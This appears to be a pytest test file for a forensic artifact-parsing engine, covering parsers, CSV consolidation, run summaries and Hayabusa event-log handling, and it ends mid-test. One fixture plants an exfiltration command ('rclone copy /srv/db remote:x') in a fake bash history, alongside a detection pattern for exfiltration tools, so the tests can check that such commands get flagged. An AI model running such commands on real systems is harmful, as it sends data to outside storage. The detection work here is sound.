import json
import logging
from pathlib import Path

import pytest

from artifact_engine.core import consolidate
from artifact_engine.core.detector import Machine, Volume
from artifact_engine.core.runner import ParserContext, run_parser
from artifact_engine.core.runner import marker_path as runner_marker
from artifact_engine.core.scheduler import _topo_order
from artifact_engine.models import ParserManifest


def _ctx(evidence: Path, out: Path) -> ParserContext:
    # A real logger, not None: handlers call ctx.log.warning(), so passing None
    # here made the fixture disagree with the contract every handler relies on.
    return ParserContext(
        evidence=evidence, out=out, tools=evidence, assets=evidence,
        machine_name="host", volume="live", log=logging.getLogger("aeng.test"),
    )


def test_topo_order_respects_dependencies():
    a = ParserManifest(id="a", handler="m:f")
    b = ParserManifest(id="b", handler="m:f", depends_on=["a"])
    order = [p.id for p in _topo_order([b, a])]
    assert order.index("a") < order.index("b")


def test_build_argv_preserves_spaces(tmp_path):
    from artifact_engine.core.runner import _build_argv
    ctx = _ctx(Path(r"C:\a b\C"), Path(r"C:\a b\C\CSVs"))
    binary = Path(r"C:\Artifact Engine\mft.exe")
    argv = _build_argv(["{binary}", "transcode", "{evidence}/$MFT"], ctx, binary)
    assert argv[0] == r"C:\Artifact Engine\mft.exe"   # single arg despite the space
    assert argv[1] == "transcode"
    assert argv[2] == r"C:\a b\C/$MFT"


def test_runner_skips_when_requirement_missing(tmp_path):
    p = ParserManifest(id="x", handler="m:f", requires=["no_existe"])
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))
    assert r.status == "skipped"


def test_handler_bash_history(tmp_path):
    alice = tmp_path / "[root]" / "home" / "alice"
    alice.mkdir(parents=True)
    (alice / ".bash_history").write_text("ls\nwhoami\n", encoding="utf-8")
    bob = tmp_path / "[root]" / "home" / "bob"
    bob.mkdir(parents=True)
    (bob / ".bash_history").write_text("id\nsudo su\nrclone copy /srv/db remote:x\n",
                                       encoding="utf-8")
    # analyst indicator list (assets == evidence in _ctx); inline comment stripped
    (tmp_path / "suspicious_tools.txt").write_text(
        "exfil_tool = \\brclone\\b|\\bmega(cmd|sync)\\b   # exfil staging\n",
        encoding="utf-8")

    p = ParserManifest(id="bash", handler="artifact_engine.handlers.lin_bash:run")
    r = run_parser(p, _ctx(tmp_path, tmp_path / "CSVs"))

    assert r.status == "ok"
    out = (tmp_path / "CSVs" / "art_shell_history.csv").read_text(encoding="utf-8")
    assert "1,alice,bash,,,,ls" in out
    assert "2,alice,bash,,,,whoami" in out
    assert "1,bob,bash,,,,id" in out         # sequential id resets per user
    assert "2,bob,bash,,,,sudo su" in out
    assert "3,bob,bash,,yes,exfil_tool,rclone copy /srv/db remote:x" in out


def test_runner_idempotent_unless_forced(tmp_path):
    user = tmp_path / "[root]" / "home" / "alice"
    user.mkdir(parents=True)
    (user / ".bash_history").write_text("ls\n", encoding="utf-8")
    p = ParserManifest(id="bash", handler="artifact_engine.handlers.lin_bash:run")
    ctx = _ctx(tmp_path, tmp_path / "CSVs")

    assert run_parser(p, ctx).status == "ok"
    r2 = run_parser(p, ctx)               # already done -> skipped
    # Its own status, not "skipped": `skipped` is a statement about the MACHINE
    # (no such artifact here) and this is a statement about an earlier run that
    # completed. Conflating them made a re-run's summary describe a host with
    # almost nothing on it -- see `runner.cached_run`.
    assert r2.status == "cached" and "parsed" in r2.detail
    assert run_parser(p, ctx, force=True).status == "ok"   # force re-runs


def test_clean_output_names(tmp_path):
    from artifact_engine.core.runner import _clean_output_names
    (tmp_path / "20260620231505_Amcache_ProgramEntries.csv").write_text("a")
    (tmp_path / "20260620211506_SrumECmd_NetworkUsages_Output.csv").write_text("b")
    (tmp_path / "BamDam.csv").write_text("c")  # RECmd canonical --csvf output
    sub = tmp_path / "20260621084411"          # RECmd redundant timestamp subfolder
    sub.mkdir()
    (sub / "BamDam_BamDam.csv").write_text("c")
    (tmp_path / "Security.csv").write_text("d")  # already clean, untouched

    _clean_output_names(tmp_path, before=set())

    names = {p.name for p in tmp_path.glob("*.csv")}
    assert names == {"Amcache_ProgramEntries.csv", "SrumECmd_NetworkUsages.csv", "BamDam.csv", "Security.csv"}
    assert not sub.exists()  # timestamp subfolder dropped


def test_clean_output_names_with_short(tmp_path):
    from artifact_engine.core.runner import _clean_output_names
    # SrumECmd / SBECmd ignore --csvf: short normalizes the prefix (one dir per parser)
    srum = tmp_path / "srum"
    srum.mkdir()
    (srum / "20260620211506_SrumECmd_NetworkUsages_Output.csv").write_text("a")
    (srum / "jdoe_UsrClass.csv").write_text("b")  # (SBECmd-style per-user file)
    (srum / "20260620211506_SrumECmd_AppResourceUseInfo_Output.csv").write_text("c")
    _clean_output_names(srum, before=set(), short="art_srum",
                        subtypes={"AppResourceUseInfo": "app_resource_use"})
    # tool prefix replaced, the subtype in snake_case (v0.7.171) or as `subtypes` names it
    assert (srum / "art_srum_network_usages.csv").is_file()
    assert (srum / "art_srum_app_resource_use.csv").is_file()
    assert (srum / "art_srum_jdoe_usr_class.csv").is_file()       # plain name prefixed

    db = tmp_path / "deepblue"
    db.mkdir()
    (db / "DeepBlue-Security.csv").write_text("c")            # deepblue handler output
    _clean_output_names(db, before=set(), short="deepblue")
    assert (db / "deepblue_security.csv").is_file()

    # a tool that names its files after --csvf already carries the prefix
    am = tmp_path / "amcache"
    am.mkdir()
    (am / "20260620231505_art_amcache_UnassociatedFileEntries.csv").write_text("d")
    _clean_output_names(am, before=set(), short="art_amcache",
                        subtypes={"UnassociatedFileEntries": "unassociated_files"})
    assert (am / "art_amcache_unassociated_files.csv").is_file()


def test_machine_info_handler_no_hives(tmp_path):
    import json

    from artifact_engine.handlers import win_systeminfo
    out = tmp_path / "CSVs"
    win_systeminfo.run(_ctx(tmp_path, out))  # no hives: must not crash
    data = json.loads((out / "art_machine_info.json").read_text(encoding="utf-8"))
    assert data["volume"] == "live"


def test_report_includes_machine_info(tmp_path):
    from artifact_engine.core import report
    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "art_machine_info.json").write_text(
        '{"machine_name":"HOST1","product_name":"Windows 10","build":"19045",'
        '"IPs":["10.0.0.5"],"users":{"alice":"S-1-5-21"}}',
        encoding="utf-8",
    )
    m = Machine("x", "windows", "kape", "windows_kape", tmp_path, "src", [Volume("C", tmp_path, True)])
    report.build(m, [])
    txt = (tmp_path / "report.txt").read_text(encoding="utf-8")
    assert "HOST1" in txt and "10.0.0.5" in txt and "alice" in txt


def test_consolidate_builds_db_and_xlsx(tmp_path):
    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text("a,b\n1,2\n3,4\n", encoding="utf-8")
    m = Machine("host", "linux", "uac", "linux_uac", tmp_path, "src", [Volume("live", tmp_path, True)])

    consolidate.build(m)

    assert (tmp_path / "host.db").is_file()
    assert (tmp_path / "host.xlsx").is_file()


def test_the_xlsx_keeps_every_column_of_every_row(tmp_path):
    """Regression: pandas writes cells COLUMN by column and xlsxwriter's
    constant_memory mode drops anything written back into an already flushed row,
    so `to_excel` produced sheets whose columns past the first were empty except
    on the last row -- silently, in the file the analyst actually opens."""
    import pandas as pd

    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text(
        "a,b,c\n1,x,p\n2,y,q\n3,z,\n", encoding="utf-8")
    m = Machine("host", "linux", "uac", "linux_uac", tmp_path, "src",
                [Volume("live", tmp_path, True)])

    consolidate.build(m)

    df = pd.read_excel(tmp_path / "host.xlsx", sheet_name="foo")
    assert list(df.columns) == ["a", "b", "c"]
    assert list(df["a"]) == [1, 2, 3]
    assert list(df["b"]) == ["x", "y", "z"]
    assert list(df["c"][:2]) == ["p", "q"]
    assert pd.isna(df["c"][2])              # an empty cell stays empty


def test_consolidate_reports_progress_steps(tmp_path):
    """on_step fires once per input file (db pass) and once per .xlsx sheet."""
    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    (tmp_path / "JSONs").mkdir()
    (tmp_path / "JSONs" / "procs.json").write_text('[{"pid":1}]', encoding="utf-8")
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])

    calls: list[int] = []
    consolidate.build(m, on_step=lambda: calls.append(1))

    # 2 inputs (db pass) + 2 sheets (both fit Excel -> xlsx pass) = 4 steps.
    assert consolidate.count_inputs(m) == 2
    assert len(calls) == 4


def test_consolidate_emit_xlsx_false_skips_excel(tmp_path):
    """emit_xlsx=False builds only the .db (the big speed-up: no .xlsx pass)."""
    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])

    steps: list[int] = []
    consolidate.build(m, on_step=lambda: steps.append(1), emit_xlsx=False)

    assert (tmp_path / "host.db").is_file()
    assert not (tmp_path / "host.xlsx").exists()
    assert len(steps) == 1            # only the read/db step, no xlsx step


def test_consolidate_emit_db_false_skips_sqlite(tmp_path):
    """emit_db=False builds only the .xlsx (no .db)."""
    import openpyxl

    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])

    consolidate.build(m, emit_db=False)

    assert not (tmp_path / "host.db").exists()
    wb = openpyxl.load_workbook(tmp_path / "host.xlsx", read_only=True)
    assert "foo" in set(wb.sheetnames)
    wb.close()


def test_count_inputs_counts_csv_and_json(tmp_path):
    (tmp_path / "CSVs" / "Registry").mkdir(parents=True)
    (tmp_path / "CSVs" / "Registry" / "a.csv").write_text("x\n1\n", encoding="utf-8")
    (tmp_path / "CSVs" / "b.csv").write_text("x\n1\n", encoding="utf-8")
    (tmp_path / "JSONs").mkdir()
    (tmp_path / "JSONs" / "c.json").write_text("[]", encoding="utf-8")
    m = Machine("h", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])
    assert consolidate.count_inputs(m) == 3   # 2 csv (recursive) + 1 json


def test_live_machine_excludes_nested_vss_csvs(tmp_path):
    """A VSS<n> subfolder under the live machine's CSVs/ (stale pre-refactor output)
    must NOT be consolidated into the live machine's .db -- VSS is its own machine."""
    (tmp_path / "CSVs" / "Filesystem").mkdir(parents=True)
    (tmp_path / "CSVs" / "Filesystem" / "mft.csv").write_text("a\n1\n", encoding="utf-8")
    # nested VSS output that used to live under C in the old design
    (tmp_path / "CSVs" / "VSS1" / "Filesystem").mkdir(parents=True)
    (tmp_path / "CSVs" / "VSS1" / "Filesystem" / "mft.csv").write_text("a\n9\n", encoding="utf-8")
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])
    assert consolidate.count_inputs(m) == 1                     # VSS1 excluded
    assert consolidate._iter_csvs(tmp_path / "CSVs") == [tmp_path / "CSVs" / "Filesystem" / "mft.csv"]
    consolidate.build(m)
    import sqlite3
    conn = sqlite3.connect(tmp_path / "host.db")
    tables = {r[0] for r in conn.execute("SELECT name FROM sqlite_master WHERE type='table'")}
    conn.close()
    assert tables == {"mft"}                                    # only the live copy, no VSS table


def test_consolidate_machine_worker_reports_to_queue(tmp_path):
    """The pool worker builds outputs, pushes step ticks + a final done marker
    tagged with its index, and returns (idx, None) on success."""
    import queue as _queue

    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])
    q: _queue.Queue = _queue.Queue()

    idx, err = consolidate.consolidate_machine(3, m, q)

    assert (idx, err) == (3, None)
    assert (tmp_path / "host.db").is_file() and (tmp_path / "host.xlsx").is_file()
    items = []
    while not q.empty():
        items.append(q.get())
    assert all(it[0] == 3 for it in items)   # every tick tagged with our index
    assert (3, True) in items                # at least one step
    assert items[-1] == (3, False)           # final done marker last


def test_consolidate_machine_worker_pickles_for_process_pool():
    """Args submitted to the process pool (Machine + bools) must be picklable."""
    import pickle

    m = Machine("h", "windows", "kape", "windows_kape", Path("/x"), "src",
                [Volume("C", Path("/x"), True)])
    back = pickle.loads(pickle.dumps((0, m, True, False)))
    assert back[1].name == "h" and back[1].volumes[0].name == "C"


def test_consolidate_all_multi_machine_thread_path(tmp_path):
    """_consolidate_all over 2 machines (parse_processes=false -> thread path):
    both get their .db/.xlsx and report.txt; the drain/report plumbing holds."""
    from artifact_engine import cli
    from artifact_engine.config import Config

    results = []
    for name in ("A", "B"):
        d = tmp_path / name
        (d / "CSVs").mkdir(parents=True)
        (d / "CSVs" / "foo.csv").write_text("a,b\n1,2\n", encoding="utf-8")
        m = Machine(name, "windows", "kape", "windows_kape", d, "src",
                    [Volume("C", d, True)])
        results.append((m, []))

    cli._consolidate_all(results, Config(max_workers=2, parse_processes=False, emit_xlsx=True),
                         tmp_path)

    for name in ("A", "B"):
        assert (tmp_path / name / f"{name}.db").is_file()
        assert (tmp_path / name / f"{name}.xlsx").is_file()
        assert (tmp_path / name / "report.txt").is_file()


def test_cleanup_outputs_removes_scratch_and_empty_jsons(tmp_path):
    from artifact_engine.core.scheduler import cleanup_outputs
    (tmp_path / "CSVs" / "Registry").mkdir(parents=True)
    (tmp_path / "CSVs" / "Registry" / "reg.csv").write_text("a\n1\n", encoding="utf-8")
    (tmp_path / "CSVs" / "Registry" / ".work_reg_x").mkdir()      # leftover scratch
    (tmp_path / "JSONs").mkdir()                                  # empty (no LiveResponse)
    m = Machine("h", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])

    cleanup_outputs(m)

    assert not (tmp_path / "CSVs" / "Registry" / ".work_reg_x").exists()
    assert (tmp_path / "CSVs" / "Registry" / "reg.csv").is_file()   # real output kept
    assert not (tmp_path / "JSONs").exists()                        # empty JSONs dropped


def test_cleanup_outputs_keeps_populated_jsons(tmp_path):
    from artifact_engine.core.scheduler import cleanup_outputs
    (tmp_path / "JSONs").mkdir()
    (tmp_path / "JSONs" / "processes.json").write_text("[]", encoding="utf-8")
    m = Machine("h", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])
    cleanup_outputs(m)
    assert (tmp_path / "JSONs" / "processes.json").is_file()         # not removed


def test_consolidate_includes_liveresponse_json(tmp_path):
    """LiveResponse json/ artifacts (and suspicious findings) land in .db/.xlsx
    with an art_lr_ prefix (the findings as alert_lr), alongside the CSV tables."""
    import json
    import sqlite3

    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "foo.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    js = tmp_path / "JSONs"
    js.mkdir()
    # array of objects (a normalised artifact); nested dict kept as JSON text
    (js / "processes.json").write_text(
        json.dumps([{"Pid": 1, "Name": "a", "Hash": {"MD5": "x"}}, {"Pid": 2, "Name": "b"}]),
        encoding="utf-8")
    # suspicious.json: the findings array is the table
    (js / "suspicious.json").write_text(
        json.dumps({"machine": "h", "counts": {"total": 1},
                    "findings": [{"rule": "r", "severity": "high", "detail": "d",
                                  "fields": {"k": "v"}}]}), encoding="utf-8")
    (js / "empty.json").write_text("[]", encoding="utf-8")     # 0 rows -> no table

    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])
    consolidate.build(m)

    con = sqlite3.connect(tmp_path / "host.db")
    tables = {r[0] for r in con.execute("select name from sqlite_master where type='table'")}
    assert {"foo", "art_lr_processes", "alert_lr"} <= tables
    assert "art_lr_empty" not in tables                            # empty array dropped
    assert con.execute("select count(*) from art_lr_processes").fetchone()[0] == 2
    # nested dict serialised to JSON text, not exploded into columns
    cols = [d[1] for d in con.execute("PRAGMA table_info(art_lr_processes)")]
    assert "Hash" in cols and "Hash.MD5" not in cols
    sev = con.execute("select severity from alert_lr").fetchone()[0]
    assert sev == "high"
    con.close()
    assert (tmp_path / "host.xlsx").is_file()


def test_consolidate_no_size_filter_xlsx_guards_only_excel_limit(tmp_path, monkeypatch):
    """Every CSV lands in the .db; the .xlsx only drops sheets past Excel's row limit."""
    import sqlite3

    import openpyxl

    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "small.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    (tmp_path / "CSVs" / "big.csv").write_text(
        "a,b\n" + "1,2\n" * 5, encoding="utf-8"
    )  # 5 rows
    monkeypatch.setattr(consolidate, "_XLSX_MAX_ROWS", 4)  # so 'big' (5 rows) exceeds it
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])

    consolidate.build(m)

    con = sqlite3.connect(tmp_path / "host.db")
    tables = {r[0] for r in con.execute("select name from sqlite_master where type='table'")}
    con.close()
    assert {"small", "big"} <= tables          # .db has both, regardless of size

    wb = openpyxl.load_workbook(tmp_path / "host.xlsx", read_only=True)
    sheets = set(wb.sheetnames)
    wb.close()
    assert "small" in sheets                   # fits Excel -> in .xlsx
    assert "big" not in sheets                 # exceeds row limit -> .db only


def test_tools_lock_records_hashes(tmp_path):
    import hashlib
    import json

    from artifact_engine import cli
    from artifact_engine.models import ParserManifest, Tool, ToolSource

    (tmp_path / "EvtxECmd.exe").write_bytes(b"binary-bytes")
    p = ParserManifest(
        id="x", handler="m:f",
        tool=Tool(binary="EvtxECmd.exe", source=ToolSource(url="https://e/EvtxECmd.zip")),
    )
    cli._write_tools_lock(tmp_path, [p])

    lock = json.loads((tmp_path / "tools.lock.json").read_text(encoding="utf-8"))
    assert lock["EvtxECmd.exe"]["sha256"] == hashlib.sha256(b"binary-bytes").hexdigest()
    assert lock["EvtxECmd.exe"]["source"].endswith("EvtxECmd.zip")


def test_run_summary_aggregates(tmp_path):
    import json

    from artifact_engine.core import report
    from artifact_engine.core.runner import ParserRun

    m1 = Machine("A", "windows", "kape", "windows_kape", tmp_path / "A", "src",
                 [Volume("C", tmp_path / "A", True)])
    m2 = Machine("B", "linux", "uac", "linux_uac", tmp_path / "B", "src",
                 [Volume("live", tmp_path / "B", True)])
    runs1 = [ParserRun("p1", "C", "ok", 1.0, ""),
             ParserRun("p2", "C", "error", 2.0, "boom"),
             ParserRun("p3", "C", "skipped", 0.0, "artifact missing")]
    runs2 = [ParserRun("q1", "live", "ok", 5.0, ""),
             ParserRun("q2", "live", "cached", 0.0, "already parsed")]

    summary = report.build_run_summary(tmp_path, [(m1, runs1), (m2, runs2)])

    assert summary["machines"] == 2
    # A cached parser is DONE -- its tables are on disk and the marker carries the
    # fingerprint that produced them -- so it counts in `ok`, and is also given
    # its own number so "what this run did" stays readable.
    assert summary["totals"] == {"ok": 3, "cached": 1, "skipped": 1, "errors": 1}
    assert [m["cached"] for m in summary["per_machine"]] == [0, 1]
    assert summary["errors"][0]["parser"] == "p2"
    data = json.loads((tmp_path / "run-summary.json").read_text(encoding="utf-8"))
    assert data["totals"]["errors"] == 1
    txt = (tmp_path / "run-summary.txt").read_text(encoding="utf-8")
    assert "A" in txt and "B" in txt and "boom" in txt


def test_run_summary_long_name_does_not_collide(tmp_path):
    """A machine name as wide as the old fixed column must not touch the OS column."""
    from artifact_engine.core import report
    from artifact_engine.core.runner import ParserRun

    long_name = "sample-host-01_uac"  # 18 chars - exactly the old field width
    m = Machine(long_name, "linux", "uac", "linux_uac", tmp_path / long_name, "src",
                [Volume("live", tmp_path / long_name, True)])
    report.build_run_summary(tmp_path, [(m, [ParserRun("p", "live", "ok", 1.0, "")])])

    txt = (tmp_path / "run-summary.txt").read_text(encoding="utf-8")
    assert f"{long_name}linux" not in txt          # no collision
    assert f"{long_name}  linux" in txt            # 2-space gutter


def test_consolidate_zero_row_csv_in_both_db_and_xlsx(tmp_path):
    """A header-only CSV (parsed, no hits) is mirrored as a 0-row table AND sheet."""
    import sqlite3

    import openpyxl

    (tmp_path / "CSVs").mkdir()
    (tmp_path / "CSVs" / "nohits.csv").write_text("col1,col2\n", encoding="utf-8")
    m = Machine("host", "windows", "kape", "windows_kape", tmp_path, "src",
                [Volume("C", tmp_path, True)])

    consolidate.build(m)

    con = sqlite3.connect(tmp_path / "host.db")
    tables = {r[0] for r in con.execute("select name from sqlite_master where type='table'")}
    con.close()
    wb = openpyxl.load_workbook(tmp_path / "host.xlsx", read_only=True)
    sheets = set(wb.sheetnames)
    wb.close()
    assert "nohits" in tables   # 0-row table kept in .db
    assert "nohits" in sheets   # and mirrored in .xlsx (parity)


def test_handler_usn_noop_without_journal(tmp_path):
    """$Extend present but no $J collected -> clean no-op, no crash, no output."""
    from artifact_engine.handlers import win_usn
    (tmp_path / "$Extend").mkdir()
    out = tmp_path / "CSVs"
    win_usn.run(_ctx(tmp_path, out))
    assert not (out / "art_usn.csv").exists()


@pytest.mark.parametrize("with_mft", [True, False])
def test_handler_usn_resolves_folders_through_the_volumes_mft(tmp_path, monkeypatch, with_mft):
    """A USN record names its folder only by entry number; MFTECmd resolves it into
    ParentPath only with the volume's $MFT (`-m`). Without it every row's folder
    was empty (AE-124). A collection with no $MFT still parses, without `-m`."""
    from artifact_engine.core import procs
    from artifact_engine.handlers import win_usn
    (tmp_path / "$Extend").mkdir()
    (tmp_path / "$Extend" / "$UsnJrnl%3A$J").write_bytes(b"\x00")
    if with_mft:
        (tmp_path / "$MFT").write_bytes(b"FILE0")
    (tmp_path / "MFTECmd").mkdir()
    (tmp_path / "MFTECmd" / "MFTECmd.exe").write_bytes(b"")
    seen = []

    def run(cmd, timeout=None, **kw):
        seen.append(cmd)
        return 0, "", ""

    monkeypatch.setattr(procs, "run", run)
    win_usn.run(_ctx(tmp_path, tmp_path / "CSVs"))
    cmd = seen[0]
    if with_mft:
        assert cmd[cmd.index("-m") + 1] == str(tmp_path / "$MFT")
    else:
        assert "-m" not in cmd


def test_handler_timeline_noop_without_db(tmp_path):
    """No ActivitiesCache.db -> HandlerSkip (reported skipped, no .done marker)."""
    import pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_timeline
    (tmp_path / "Users").mkdir()
    with pytest.raises(HandlerSkip):
        win_timeline.run(_ctx(tmp_path, tmp_path / "CSVs"))


def test_handler_sum_noop_without_mdb(tmp_path):
    """SUM dir present but no .mdb -> clean no-op (doesn't require SumECmd/esentutl)."""
    from artifact_engine.handlers import win_sum
    (tmp_path / "Windows" / "System32" / "LogFiles" / "SUM").mkdir(parents=True)
    win_sum.run(_ctx(tmp_path, tmp_path / "CSVs"))  # must not raise


def test_handler_sum_recovers_the_copy_not_the_logged_path(tmp_path, monkeypatch):
    """esentutl /r without /d replays into the path the logs recorded -- on the
    analysis host, its own SUM database."""
    from artifact_engine.handlers import win_sum
    sum_dir = tmp_path / "Windows" / "System32" / "LogFiles" / "SUM"
    sum_dir.mkdir(parents=True)
    (sum_dir / "Current.mdb").write_bytes(b"x")
    (tmp_path / "SumECmd.exe").write_bytes(b"")
    calls = []

    def fake_run(argv, timeout=None, cwd=None):
        calls.append((list(argv), cwd))
        if argv[0].endswith("SumECmd.exe"):
            (Path(argv[argv.index("--csv") + 1]) / "x.csv").write_text("a\n", encoding="utf-8")
        return 0, "", ""

    monkeypatch.setattr(win_sum.procs, "run", fake_run)
    ctx = _ctx(tmp_path, tmp_path / "CSVs")
    ctx.tools = tmp_path
    win_sum.run(ctx)
    rec = next((a, cwd) for a, cwd in calls if "/r" in a)
    assert rec[0][rec[0].index("/d") + 1] == rec[1]                # the copy, from the copy
    assert str(sum_dir) not in " ".join(rec[0])


def test_handler_hayabusa_without_binary_errs_only_with_logs(tmp_path):
    """No hayabusa in tools/: event logs left unread are an error (AE-138); with
    none, there was nothing to read and it is a skip."""
    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers import win_eventlogs_hayabusa
    ctx = _ctx(tmp_path, tmp_path / "CSVs")                   # tools = tmp_path (no hayabusa/)
    with pytest.raises(HandlerSkip, match="no EVTX logs"):
        win_eventlogs_hayabusa.run(ctx)
    logs = tmp_path / "Windows" / "System32" / "winevt" / "Logs"
    logs.mkdir(parents=True)
    (logs / "Security.evtx").write_bytes(b"ElfFile\x00")     # presence only
    with pytest.raises(RuntimeError, match="hayabusa not installed"):
        win_eventlogs_hayabusa.run(ctx)
    assert not (tmp_path / "CSVs" / "alert_hayabusa_timeline.csv").exists()


def test_event_logs_that_cannot_be_listed_are_not_no_event_logs(tmp_path, monkeypatch):
    """AE-138: a folder that cannot be listed may hold logs; it is no skip."""
    import os

    from artifact_engine.handlers import win_eventlogs_hayabusa
    (tmp_path / "Windows" / "System32" / "winevt" / "Logs").mkdir(parents=True)

    def denied(real):
        def call(path="."):
            if os.path.basename(os.fspath(path)) == "Logs":
                raise PermissionError(13, "denied", os.fspath(path))
            return real(path)
        return call

    monkeypatch.setattr(os, "scandir", denied(os.scandir))
    monkeypatch.setattr(os, "listdir", denied(os.listdir))
    with pytest.raises(PermissionError):
        win_eventlogs_hayabusa.run(_ctx(tmp_path, tmp_path / "CSVs"))


def test_handler_hayabusa_names_a_binary_that_is_not_executable(tmp_path):
    """MEASURED on Kali: unpacked `-rw-r--r--`, the parser failed with bare
    PermissionErrors. The tool is installed and the logs are there, so it is an
    error -- and one that names the fix."""
    import os

    import pytest

    from artifact_engine.handlers import win_eventlogs_hayabusa

    if os.name == "nt":
        pytest.skip("an execute bit exists only on POSIX")
    logs = tmp_path / "Windows" / "System32" / "winevt" / "Logs"
    logs.mkdir(parents=True)
    (logs / "Security.evtx").write_bytes(b"ElfFile\x00")
    exe = tmp_path / "hayabusa" / "hayabusa-4.1.0-lin-x64-gnu"
    exe.parent.mkdir()
    exe.write_bytes(b"\x7fELF")
    exe.chmod(0o644)
    ctx = _ctx(tmp_path, tmp_path / "CSVs")

    with pytest.raises(RuntimeError, match="not executable"):
        win_eventlogs_hayabusa.run(ctx)


# The commands block of `hayabusa help`, synthetic and abridged, as each major
# version prints it.
_HAYABUSA_HELP_3 = (
    "Hayabusa v3.10.0\n"
    "Commands:\n"
    "  computer-metrics         Output the total number of events\n"
    "  csv-timeline             Create a DFIR timeline and save it in CSV format\n"
    "  extract-base64           Extract and decode base64 strings from events\n"
    "  json-timeline            Create a DFIR timeline and save it in JSON/JSONL format\n"
    "  logon-summary            Output a summary of successful and failed logons\n"
)
_HAYABUSA_HELP_4 = (
    "Hayabusa v4.0.0\n"
    "Commands:\n"
    "  computer-metrics         Output the total number of events\n"
    "  dfir-timeline            Create a DFIR timeline\n"
    "  extract-base64           Extract and decode base64 strings from events\n"
    "  logon-summary            Output a summary of successful and failed logons\n"
)


def test_hayabusa_4_is_asked_for_its_dfir_timeline():
    """MEASURED: 4.0 answers `csv-timeline` with "unrecognized subcommand", exit 2."""
    from artifact_engine.handlers.win_eventlogs_hayabusa import timeline_subcommand

    assert timeline_subcommand(_HAYABUSA_HELP_4) == "dfir-timeline"
    assert timeline_subcommand(_HAYABUSA_HELP_3) == "csv-timeline"


def test_hayabusa_help_is_read_through_its_colours_and_only_by_command_name():
    from artifact_engine.handlers.win_eventlogs_hayabusa import timeline_subcommand

    coloured = "\x1b[1mCommands:\x1b[0m\n  \x1b[32mdfir-timeline\x1b[0m   Create a DFIR timeline\n"
    assert timeline_subcommand(coloured) == "dfir-timeline"
    assert timeline_subcommand("Commands:\n  search   Search the dfir-timeline output\n") is None


def _hayabusa_install(tmp_path, monkeypatch, help_text, fails=(), says=None, writes=()):
    """A tools dir holding one hayabusa build, evidence holding one log, and the
    binary's answers scripted: `fails` exit 2, `says` exit 0 printing that text,
    `writes` produce their `-o` file. Returns the subcommands it was asked for."""
    import os

    from artifact_engine.handlers import win_eventlogs_hayabusa as haya

    logs = tmp_path / "Windows" / "System32" / "winevt" / "Logs"
    logs.mkdir(parents=True)
    (logs / "Security.evtx").write_bytes(b"ElfFile\x00")
    name = "hayabusa-4.0.0-win-x64.exe" if os.name == "nt" else "hayabusa-4.0.0-lin-x64-gnu"
    exe = tmp_path / "hayabusa" / name
    exe.parent.mkdir()
    exe.write_bytes(b"\x7fELF")
    if os.name != "nt":
        exe.chmod(0o755)
    asked: list[str] = []

    def fake_run(argv, **kwargs):
        asked.append(argv[1])
        if argv[1] == "help":
            return 0, help_text, ""
        if argv[1] in writes:
            Path(argv[argv.index("-o") + 1]).write_text("Timestamp,RuleTitle\nx,y\n",
                                                       encoding="utf-8")
        if argv[1] in fails:
            return 2, "", f"error: unrecognized subcommand '{argv[1]}'\n"
        if says and argv[1] in says:
            return 0, says[argv[1]], ""
        return 0, "", ""

    monkeypatch.setattr(haya.procs, "run", fake_run)
    return asked


def test_handler_hayabusa_runs_the_timeline_its_build_lists(tmp_path, monkeypatch):
    from artifact_engine.handlers import win_eventlogs_hayabusa as haya

    asked = _hayabusa_install(tmp_path, monkeypatch, _HAYABUSA_HELP_4)

    haya.run(_ctx(tmp_path, tmp_path / "CSVs"))

    assert asked == ["help", "dfir-timeline", "extract-base64"]   # no logon-summary


def test_handler_hayabusa_a_view_that_fails_is_an_error_not_ok(tmp_path, monkeypatch):
    """MEASURED: the timeline exited 2, the handler warned and returned, the parser
    read `ok`, and `sigma_sources` skipped a machine's Sigma detections."""
    import pytest

    from artifact_engine.handlers import win_eventlogs_hayabusa as haya

    asked = _hayabusa_install(tmp_path, monkeypatch, _HAYABUSA_HELP_3, fails=("csv-timeline",))

    with pytest.raises(RuntimeError, match="csv-timeline exit 2"):
        haya.run(_ctx(tmp_path, tmp_path / "CSVs"))
    assert asked[-1:] == ["extract-base64"], "the other view still runs"


def test_handler_hayabusa_an_error_reported_with_exit_0_is_still_an_error(tmp_path, monkeypatch):
    """MEASURED with 3.10: rules it could not find ended the timeline at once with
    "[ERROR] ... not found", exit 0, and nothing written."""
    import pytest

